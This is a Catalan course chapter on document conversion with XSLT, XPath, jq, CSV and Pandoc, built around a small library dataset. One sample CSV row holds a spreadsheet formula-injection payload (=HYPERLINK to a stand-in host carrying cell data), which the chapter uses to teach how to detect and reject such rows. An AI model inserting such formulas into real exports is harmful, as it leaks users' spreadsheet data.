# 5. Conversió i adaptació de documents per a l'intercanvi d'informació

<!-- carpeta: biblioteca -->

!!! abstract "Resultat d'aprenentatge"
    **RA5.** Realitza conversions sobre documents per a l'intercanvi de informació utilitzant tècniques, llenguatges i eines de processament.

    A la pràctica: [Guia del laboratori · A5](../a5-conversio.md).

## 5.1 Tecnologies de transformació de documents. Estàndards. Àmbits d'aplicació

### Per què es converteix

Cada sistema té el seu format, i gairebé mai coincideixen. Convertir és **adaptar** l'estructura d'un document a la que espera un altre, sense perdre informació ni canviar-ne el significat.

| Àmbit | De | A |
| --- | --- | --- |
| Publicació | Un sol original en XML o Markdown | Web, PDF, llibre electrònic |
| Integració | XML d'un proveïdor | CSV o JSON d'una aplicació |
| Migració | Exportació d'un sistema antic | Importació del nou |
| Administració pública | Dades internes | El format oficial: una factura, una declaració |
| Informes | Sortida d'una eina en XML o JSON | Una pàgina llegible |

### Tecnologies

| Tecnologia | Què fa |
| --- | --- |
| **XSLT** | Transforma XML en XML, HTML o text |
| **XPath** | Assenyala parts d'un document XML. El fan servir XSLT, XQuery i XSD |
| **XSL-FO** | Descriu pàgines impreses en XML; un processador en fa PDF |
| **CSS** per a paper | Alternativa actual a XSL-FO per a molts documents |
| **XQuery** | Consulta i transforma ([bloc 6](6-emmagatzematge.md)) |
| **jq** | Consulta i transforma JSON |
| **Pandoc** | Converteix entre formats de document: Markdown, HTML, Word, LaTeX |
| Llenguatges de programació | Quan hi ha lògica complicada o accés a altres sistemes |

### Versions d'XSLT

| Versió | Any | Què aporta |
| --- | --- | --- |
| **1.0** | 1999 | La que tenen `xsltproc` i la majoria de biblioteques |
| 2.0 | 2007 | Agrupaments, expressions regulars, tipus, diverses sortides |
| **3.0** | 2017 | JSON, processament en flux, mòduls. La implementa Saxon |

### On s'executa

[![Un document XML i tres fulls XSLT donen una pàgina HTML, un CSV i un altre XML](../assets/images/transformar-document.svg){ width="800" loading=lazy }](../assets/images/transformar-document.svg)

| Lloc | Situació |
| --- | --- |
| **Servidor** o línia d'ordres | L'habitual |
| Abans de publicar (generació estàtica) | Molt recomanable: el visitant rep HTML |
| Navegador, amb `<?xml-stylesheet?>` | **Retirat**. Chrome el va desactivar a la versió 158 (17/11/2026). Les empreses el poden mantenir amb una política fins a l'agost de 2027; Firefox i Safari també preveuen treure'l |

El motiu de la retirada és la seguretat: els navegadors només tenen XSLT 1.0, amb un codi antic i poc usat. XSLT en si continua vigent fora del navegador.

## 5.2 Descripció de l'estructura i de la sintaxi

### XPath, en una pàgina

XPath recorre l'arbre com les rutes d'un sistema de fitxers.

| Expressió | Selecciona |
| --- | --- |
| `/biblioteca/llibre` | Fills directes, des de l'arrel |
| `//autor` | Tots els `autor`, a qualsevol nivell |
| `llibre/@id` | L'atribut `id` |
| `llibre[1]` | El primer (es compta des d'1) |
| `llibre[@any > 2020]` | Els que compleixen la condició |
| `llibre[preu]` | Els que tenen preu |
| `.` i `..` | El node actual i el pare |
| `count(//llibre)` | Un nombre |

La sintaxi completa és al [bloc 6](6-emmagatzematge.md).

### Un full XSLT

És un document XML amb un conjunt de **plantilles** (*templates*). Cada plantilla diu: «quan trobis això, escriu allò».

<!-- fitxer: llista.xsl -->
```xml title="llista.xsl"
<?xml version="1.0" encoding="UTF-8"?>
<xsl:stylesheet version="1.0" xmlns:xsl="http://www.w3.org/1999/XSL/Transform">
  <xsl:output method="html" encoding="UTF-8" indent="yes"/>

  <xsl:template match="/biblioteca">
    <ul>
      <xsl:apply-templates select="llibre[@categoria='xarxes']"/>
    </ul>
  </xsl:template>

  <xsl:template match="llibre">
    <li id="{@id}"><xsl:value-of select="titol"/> (<xsl:value-of select="@any"/>)</li>
  </xsl:template>
</xsl:stylesheet>
```

<!-- prova -->
```bash
$ xsltproc llista.xsl biblioteca.xml
<ul>
<li id="L1">Introducció a les xarxes (2018)</li>
<li id="L6">Tallafocs i VPN (2020)</li>
</ul>
```

| Element | Funció |
| --- | --- |
| `xsl:stylesheet` | Arrel, amb la versió |
| `xsl:output` | Tipus de sortida: `html`, `xml` o `text` |
| `xsl:template match` | Plantilla per als nodes que coincideixen |
| `xsl:apply-templates` | Processa els nodes seleccionats amb la plantilla que els toqui |
| `xsl:value-of` | Escriu el valor d'una expressió com a text |
| `{…}` dins d'un atribut | Posa el valor d'una expressió en un atribut |

El que no porta el prefix `xsl:` es copia tal com és al resultat.

### Control

```xml
<xsl:for-each select="llibre">
  <xsl:sort select="preu" data-type="number" order="descending"/>
  …
</xsl:for-each>

<xsl:if test="preu">
  …
</xsl:if>

<xsl:choose>
  <xsl:when test="preu &gt; 35">car</xsl:when>
  <xsl:when test="preu">normal</xsl:when>
  <xsl:otherwise>donació</xsl:otherwise>
</xsl:choose>
```

- `xsl:if` no té «si no»: per a això hi ha `xsl:choose`.
- Sense `data-type="number"`, s'ordena com a text: `100` va abans que `24`.
- Dins d'un atribut, `<` s'escriu `&lt;`.

### Variables i paràmetres

```xml
<xsl:param name="categoria" select="'xarxes'"/>      <!-- es pot canviar des de fora -->
<xsl:variable name="total" select="count(//llibre)"/>
```

Es fan servir amb `$categoria`. Una variable **no es pot modificar**: XSLT és un llenguatge declaratiu. Un text literal va entre cometes simples dins de les dobles; sense, `xarxes` seria el nom d'un element.

## 5.3 Creació i utilització de plantilles. Eines i depuració

### Com tria el processador

1. Comença per l'arrel i busca una plantilla que hi coincideixi.
2. Si n'hi ha més d'una, guanya la més **específica**: `llibre[@id='L4']` abans que `llibre`.
3. Si no n'hi ha cap, aplica les **regles per defecte**: per a un element, continua pels fills; per a un text, l'escriu.

Les regles per defecte expliquen la sorpresa més habitual: textos que surten sense haver-los demanat.

<!-- fitxer: buit.xsl -->
```xml title="buit.xsl"
<xsl:stylesheet version="1.0" xmlns:xsl="http://www.w3.org/1999/XSL/Transform">
  <xsl:output method="text"/>
  <xsl:strip-space elements="*"/>
  <xsl:template match="autor | preu"/>
</xsl:stylesheet>
```

<!-- prova -->
```bash title="Només surt el que cap plantilla no ha capturat: els títols, enganxats"
$ xsltproc buit.xsl biblioteca.xml
Introducció a les xarxesSQL pas a pasCriptografia pràcticaHistòria de la informàticaLinux al servidorTallafocs i VPNEl model relacional
```

Una plantilla buida (`match="autor | preu"`) serveix per **ometre** nodes.

### Empènyer o estirar

| Estil | Com | Quan |
| --- | --- | --- |
| *Push* | `apply-templates` i una plantilla per element | Documents amb estructura variable: un article |
| *Pull* | `for-each` i `value-of` | Dades regulars: una taula |

### La plantilla identitat

Copia el document tal com és. Afegint-hi plantilles petites, es canvia només una part: és la base de moltes adaptacions.

<!-- fitxer: puja-preus.xsl -->
```xml title="puja-preus.xsl"
<xsl:stylesheet version="1.0" xmlns:xsl="http://www.w3.org/1999/XSL/Transform">
  <xsl:template match="@* | node()">
    <xsl:copy><xsl:apply-templates select="@* | node()"/></xsl:copy>
  </xsl:template>

  <xsl:template match="preu">
    <preu><xsl:value-of select="format-number(. * 1.1, '0.00')"/></preu>
  </xsl:template>
</xsl:stylesheet>
```

<!-- prova -->
```bash
$ xsltproc puja-preus.xsl biblioteca.xml | xmllint --xpath '//llibre[@id="L1"]' -
<llibre id="L1" categoria="xarxes" any="2018">
    <titol>Introducció a les xarxes</titol>
    <autor>Elena Riu</autor>
    <preu>35.75</preu>
  </llibre>
```

### Plantilles amb nom i modes

- `xsl:template name="…"` i `xsl:call-template`: com una funció, amb `xsl:with-param`.
- `mode="index"`: permet processar els mateixos nodes de dues maneres, per exemple a l'índex i al cos.

### Eines

| Eina | Versió | Ús |
| --- | --- | --- |
| `xsltproc` (libxslt) | 1.0 | Línia d'ordres |
| **Saxon** (edició HE, lliure) | 3.0 | Java, .NET, Python i línia d'ordres |
| Oxygen, extensions de l'editor | Segons el processador | Edició i depuració pas a pas |

### Depuració

| Símptoma | Causa probable |
| --- | --- |
| No surt res, o només text enganxat | Cap plantilla no coincideix. Sovint, el document té un **espai de noms** que el full no declara |
| Text que no s'ha demanat | Regles per defecte |
| Valors buits | La ruta és relativa al node actual, i no al que es pensava |
| Línies en blanc | Espais del document: `<xsl:strip-space elements="*"/>` |
| L'ordre és estrany | Falta `data-type="number"` |

Tècniques: reduir el document a un sol element; `<xsl:message>` per escriure el valor d'una expressió a la sortida d'errors; provar les rutes XPath per separat amb `xmllint --xpath`.

### Seguretat

Un full XSLT és **codi**: pot llegir fitxers amb `document()` i, amb extensions, escriure'n. No s'executen fulls de tercers sense revisar-los. `xsltproc --nonet --nowrite` impedeix accedir a la xarxa i escriure
fitxers.

## 5.4 Conversió entre diferents formats de documents

### XML a JSON

No hi ha una correspondència única. S'ha de decidir:

| Dubte | Opcions |
| --- | --- |
| Atributs | Barrejar-los amb els elements, o marcar-los amb un prefix (`"@id"`) |
| Elements repetits | Llista. **També quan n'hi ha un de sol**: si no, el tipus canvia segons les dades |
| Tipus | XML només té text: algú ha de dir que `preu` és un nombre |
| Text barrejat amb marques | No té una traducció natural |

### JSON amb `jq`

<!-- prova -->
```bash
$ jq -r '.llibres[] | select(.categoria == "xarxes") | .titol' biblioteca.json
Introducció a les xarxes
Tallafocs i VPN
$ jq -c '.llibres | group_by(.categoria) | map({categoria: .[0].categoria, llibres: length})' biblioteca.json
[{"categoria":"dades","llibres":2},{"categoria":"general","llibres":1},{"categoria":"seguretat","llibres":1},{"categoria":"sistemes","llibres":1},{"categoria":"xarxes","llibres":2}]
```

| Element | Funció |
| --- | --- |
| `.llibres[]` | Recorre la llista |
| `|` | Passa el resultat a la dreta |
| `select(…)` | Filtra |
| `{a: .b}` | Construeix un objecte |
| `map`, `group_by`, `sort_by`, `length`, `add` | Funcions de llista |
| `-r` | Escriu el text sense cometes |
| `-c` | Un resultat per línia |

### A CSV

CSV sembla senzill i és el format que dona més problemes. RFC 4180 en descriu la forma habitual: camps separats per comes, i entre cometes els que contenen comes, cometes o salts de línia; una cometa de dins
s'escriu doble.

<!-- prova -->
```bash
$ jq -r '.llibres[] | [.id, .titol, .preu] | @csv' biblioteca.json | head -4
"L1","Introducció a les xarxes",32.5
"L2","SQL pas a pas",28
"L3","Criptografia pràctica",41.9
"L4","Història de la informàtica",
```

`@csv` posa les cometes correctament. Concatenar textos amb comes a mà falla amb el primer títol que en tingui una.

| Punt a acordar | Valors habituals |
| --- | --- |
| Separador | `,` o `;` (els fulls de càlcul en català i castellà esperen `;`) |
| Decimals | `.` o `,` |
| Codificació | UTF-8, a vegades amb BOM perquè Excel el reconegui |
| Capçalera | Amb o sense |
| Dates | ISO 8601: `2026-12-01` |

!!! danger "Fórmules amagades"
    Un full de càlcul executa com a fórmula una cel·la que comença per `=`, `+`, `-` o `@`. Un nom com `=HYPERLINK(…)` que ve de fora pot enviar dades. Neutralitza'l en exportar, per exemple amb un
    apòstrof al davant, o rebutja'l.

### Documents de text

```bash
$ pandoc informe.md -o informe.html --standalone
$ pandoc informe.md -o informe.docx
```

Un sol original en Markdown dona pàgina web, document de text i, amb un motor de composició, PDF.

### Comprovar una conversió

1. **Recompte**: entren 7 llibres, en surten 7.
2. **Sumes** dels camps numèrics.
3. **Casos difícils**: accents, cometes, comes, camps buits, elements repetits.
4. **Validar** el resultat amb el seu esquema.
5. Tornar a l'original i comparar, si la conversió és reversible.

## Complements

### Conversió i pèrdua d'informació

| Conversió | Què es pot perdre |
| --- | --- |
| XML a CSV | La jerarquia: els dos autors d'un llibre han d'anar en una cel·la o en dues files |
| YAML a JSON | Els comentaris |
| Word a Markdown | El format fi, els canvis registrats |
| HTML a text | Els enllaços i l'estructura |

Es documenta què s'ha perdut i es conserva l'original.

### Agrupar amb XSLT 2.0 i 3.0

`xsl:for-each-group` agrupa nodes per un valor, una feina que a la versió 1.0 demana una tècnica complicada (*Muenchian grouping*). Si els informes necessiten agrupaments, és un bon motiu per fer servir Saxon.

## Aprofundiment

### Agrupar sense `group by`

Quants llibres hi ha per categoria i quant valen? XSLT 1.0 no sap agrupar, i es fa amb una **clau** (tècnica de Muench):

<!-- fitxer: grups.xsl -->
```xml title="grups.xsl"
<xsl:stylesheet version="1.0" xmlns:xsl="http://www.w3.org/1999/XSL/Transform">
  <xsl:output method="text" encoding="UTF-8"/>
  <xsl:key name="per-categoria" match="llibre" use="@categoria"/>
  <xsl:template match="/biblioteca">
    <xsl:for-each select="llibre[generate-id() = generate-id(key('per-categoria', @categoria)[1])]">
      <xsl:sort select="@categoria"/>
      <xsl:variable name="grup" select="key('per-categoria', @categoria)"/>
      <xsl:value-of select="concat(@categoria, ': ', count($grup), ' llibres, ', format-number(sum($grup/preu), '0.00'), ' €&#10;')"/>
    </xsl:for-each>
  </xsl:template>
</xsl:stylesheet>
```

<!-- prova -->
```bash
$ xsltproc grups.xsl biblioteca.xml
dades: 2 llibres, 52.00 €
general: 1 llibres, 0.00 €
seguretat: 1 llibres, 41.90 €
sistemes: 1 llibres, 35.00 €
xarxes: 2 llibres, 71.50 €
```

El `for-each` es queda només amb el **primer** llibre de cada categoria; la clau porta la resta. El mateix en XSLT 3.0, amb Saxon:

```xml
<xsl:for-each-group select="llibre" group-by="@categoria">
  <xsl:sort select="current-grouping-key()"/>
  <xsl:value-of select="current-grouping-key(), count(current-group()), sum(current-group()/preu)"/>
</xsl:for-each-group>
```

### Dos autors en una columna

Passar a CSV un llibre amb dos autors obliga a **decidir**:

| Opció | Resultat | Quan |
| --- | --- | --- |
| Una cel·la amb separador intern | `"Elena Riu; Sofia Keller"` | Informe per llegir |
| Una fila per autor | Dues files, amb el títol repetit | Per importar en una base. Compte en sumar preus: es comptarien dues vegades |
| Dos fitxers | `llibres.csv` i `autors.csv` | La més correcta |

<!-- fitxer: a-csv.xsl -->
```xml title="a-csv.xsl"
<xsl:stylesheet version="1.0" xmlns:xsl="http://www.w3.org/1999/XSL/Transform">
  <xsl:output method="text" encoding="UTF-8"/>
  <xsl:strip-space elements="*"/>
  <xsl:template match="/biblioteca">
    <xsl:text>id;titol;autors;preu&#10;</xsl:text>
    <xsl:apply-templates select="llibre"/>
  </xsl:template>
  <xsl:template match="llibre">
    <xsl:value-of select="concat(@id, ';&quot;', titol, '&quot;;&quot;')"/>
    <xsl:for-each select="autor">
      <xsl:if test="position() &gt; 1"><xsl:text>, </xsl:text></xsl:if>
      <xsl:value-of select="."/>
    </xsl:for-each>
    <xsl:value-of select="concat('&quot;;', translate(preu, '.', ','), '&#10;')"/>
  </xsl:template>
</xsl:stylesheet>
```

<!-- prova -->
```bash
$ xsltproc a-csv.xsl biblioteca.xml | sed -n '1p;5,7p'
id;titol;autors;preu
L4;"Història de la informàtica";"Elena Riu";
L5;"Linux al servidor";"Marc Dalmau";35,00
L6;"Tallafocs i VPN";"Elena Riu, Sofia Keller";39,00
```

`translate(preu, '.', ',')` posa la coma decimal que espera un full de càlcul en català. L'exemple té un punt feble: si un títol portés cometes, el CSV es trencaria. Amb `jq` i `@csv` no passaria.

### El CSV que torna

<!-- fitxer: entrada.csv -->
```text title="entrada.csv"
id;titol;preu
L10;"Xarxes; guia ràpida";12,50
L11;=HYPERLINK("https://dolent.example?d="&A1);9,00
L12;Sense preu;
```

<!-- fitxer: llegeix.py -->
```python title="llegeix.py"
import csv, json

files = []
with open("entrada.csv", encoding="utf-8-sig", newline="") as f:     # utf-8-sig: treu el BOM, si n'hi ha
    for n, fila in enumerate(csv.DictReader(f, delimiter=";"), start=2):
        if fila["titol"][:1] in "=+-@":
            print(f"línia {n}: rebutjada, sembla una fórmula")
            continue
        preu = fila["preu"].replace(",", ".")
        files.append({"id": fila["id"], "titol": fila["titol"], "preu": float(preu) if preu else None})
print(json.dumps(files, ensure_ascii=False, indent=1))
```

<!-- prova -->
```bash
$ python3 llegeix.py
línia 3: rebutjada, sembla una fórmula
[
 {
  "id": "L10",
  "titol": "Xarxes; guia ràpida",
  "preu": 12.5
 },
 {
  "id": "L12",
  "titol": "Sense preu",
  "preu": null
 }
]
```

Un `split(";")` hauria partit «Xarxes; guia ràpida» en dues columnes. El CSV es llegeix **sempre** amb una biblioteca.

### Actualitzar un JSON sense obrir-lo

<!-- prova -->
```bash title="Pujar un 10 % els llibres de xarxes, i comprovar-ho"
$ jq '(.llibres[] | select(.categoria == "xarxes") | .preu) |= (. * 110 | round / 100)' biblioteca.json > nou.json
$ jq -c '[.llibres[] | select(.categoria == "xarxes") | {id, preu}]' biblioteca.json nou.json
[{"id":"L1","preu":32.5},{"id":"L6","preu":39}]
[{"id":"L1","preu":35.75},{"id":"L6","preu":42.9}]
$ jq -s 'map(.llibres | length)' biblioteca.json nou.json
[
  7,
  7
]
```

L'error clàssic és `jq … fitxer.json > fitxer.json`: l'intèrpret d'ordres **buida** el fitxer abans que `jq` el llegeixi. S'escriu en un altre fitxer, es comprova i es reanomena.

### Una conversió, quatre comprovacions

<!-- fitxer: comprova.sh -->
```bash title="comprova.sh"
xml=biblioteca.xml json=biblioteca.json
mira() { [ "$2" = "$3" ] && echo "BÉ    $1: $2" || echo "FALLA $1: $2 i $3"; }
mira "llibres"    "$(xmllint --xpath 'count(//llibre)' $xml)"            "$(jq '.llibres | length' $json)"
mira "autors"     "$(xmllint --xpath 'count(//autor)' $xml)"             "$(jq '[.llibres[].autors[]] | length' $json)"
mira "sense preu" "$(xmllint --xpath 'count(//llibre[not(preu)])' $xml)" "$(jq '[.llibres[] | select(.preu == null)] | length' $json)"
mira "suma"       "$(xmllint --xpath 'sum(//preu)' $xml)"                "$(jq '[.llibres[].preu // 0] | add' $json)"
```

<!-- prova -->
```bash
$ bash comprova.sh
BÉ    llibres: 7
BÉ    autors: 8
BÉ    sense preu: 1
BÉ    suma: 200.4
```

El **recompte** detecta files perdudes; la **suma**, decimals mal llegits; els **nuls**, valors que s'han convertit en zero o en text buit.

### Quina eina

| Tasca | Eina |
| --- | --- |
| Treure un valor d'un XML en un guió | `xmllint --xpath` |
| XML a HTML, moltes pàgines iguals | XSLT |
| Canviar una part d'un XML i deixar la resta | XSLT amb la plantilla identitat |
| Resposta d'una API | `jq` |
| Reunir dades de tres llocs amb regles de negoci | Python |
| Un informe en Markdown a PDF i Word | Pandoc |
| Treure un valor d'XML o JSON amb `grep` | **Cap**: funciona fins que canvia un salt de línia |

## Exercicis resolts

??? example "1. Per què no surt res?"
    Un full amb `match="factura"` no troba res en un document que comença per `<factura xmlns="urn:exemple:factura">`. Arregla-ho.

    El full ha de declarar l'espai i fer servir un prefix:

    ```xml
    <xsl:stylesheet version="1.0" xmlns:xsl="http://www.w3.org/1999/XSL/Transform"
                    xmlns:f="urn:exemple:factura" exclude-result-prefixes="f">
      <xsl:template match="f:factura">…
    ```

    El prefix pot ser qualsevol; el que ha de coincidir és l'URI. `exclude-result-prefixes` evita que surti al resultat.

??? example "2. Preveu la sortida"
    `jq -r '.llibres | map(select(.preu > 35)) | length' biblioteca.json`

    **2**: el de 41,90 i el de 39. El de 35 no, perquè `>` no inclou la igualtat. I el que té `null` tampoc: per a `jq`, `null` és més petit que qualsevol nombre. Amb `< 35`, en canvi, **sí** que hi sortiria, i és un error fàcil de passar per alt.

??? example "3. Dissenya la conversió"
    Un proveïdor envia un XML cada nit i l'ERP importa CSV. Escriu els passos del guió.

    1. Baixar-lo a una carpeta temporal. 2. **Validar-lo** amb el nostre XSD; si falla, avisar i conservar el d'ahir. 3. Transformar-lo. 4. Comprovar recompte i suma. 5. Comparar amb ahir: si han desaparegut la meitat dels productes, **aturar-se**. 6. Importar. 7. Arxivar l'original amb la data. 8. Registrar el resultat.

??? example "4. HTML segur des de XSLT"
    Un títol conté `<script>`. Surt escapat a l'HTML generat amb `xsl:value-of`? I amb `disable-output-escaping="yes"`?

    Amb `value-of`, **sí**: surt `&lt;script&gt;`. Amb l'atribut, **no**, i s'executa. És l'equivalent d'`innerHTML`: només per a contingut propi, i gairebé mai.

## Preguntes de repàs

??? question "El full XSLT no té cap error, però la sortida és tot el text del document. Què ha passat?"
    Cap plantilla no coincideix i s'han aplicat les regles per defecte. El primer que s'ha de mirar és si el document té un espai de noms.

??? question "Per què una variable d'XSLT no pot servir de comptador?"
    Perquè no es pot modificar un cop té valor. Es fa servir `position()` o `count()`.

??? question "Un llibre té un autor i un altre en té dos. Com els escrius en JSON?"
    Sempre amb una llista, `"autors": ["…"]`, encara que només n'hi hagi un. Així el programa que ho llegeix no ha de distingir casos.

??? question "Per què s'ordena malament `9, 10, 100`?"
    Perquè s'ha ordenat com a text. Cal `data-type="number"` a XSLT, o nombres i no cadenes a JSON.

??? question "XSLT és mort perquè els navegadors el retiren?"
    No. Es retira del navegador; continua sent la manera habitual de transformar XML al servidor.
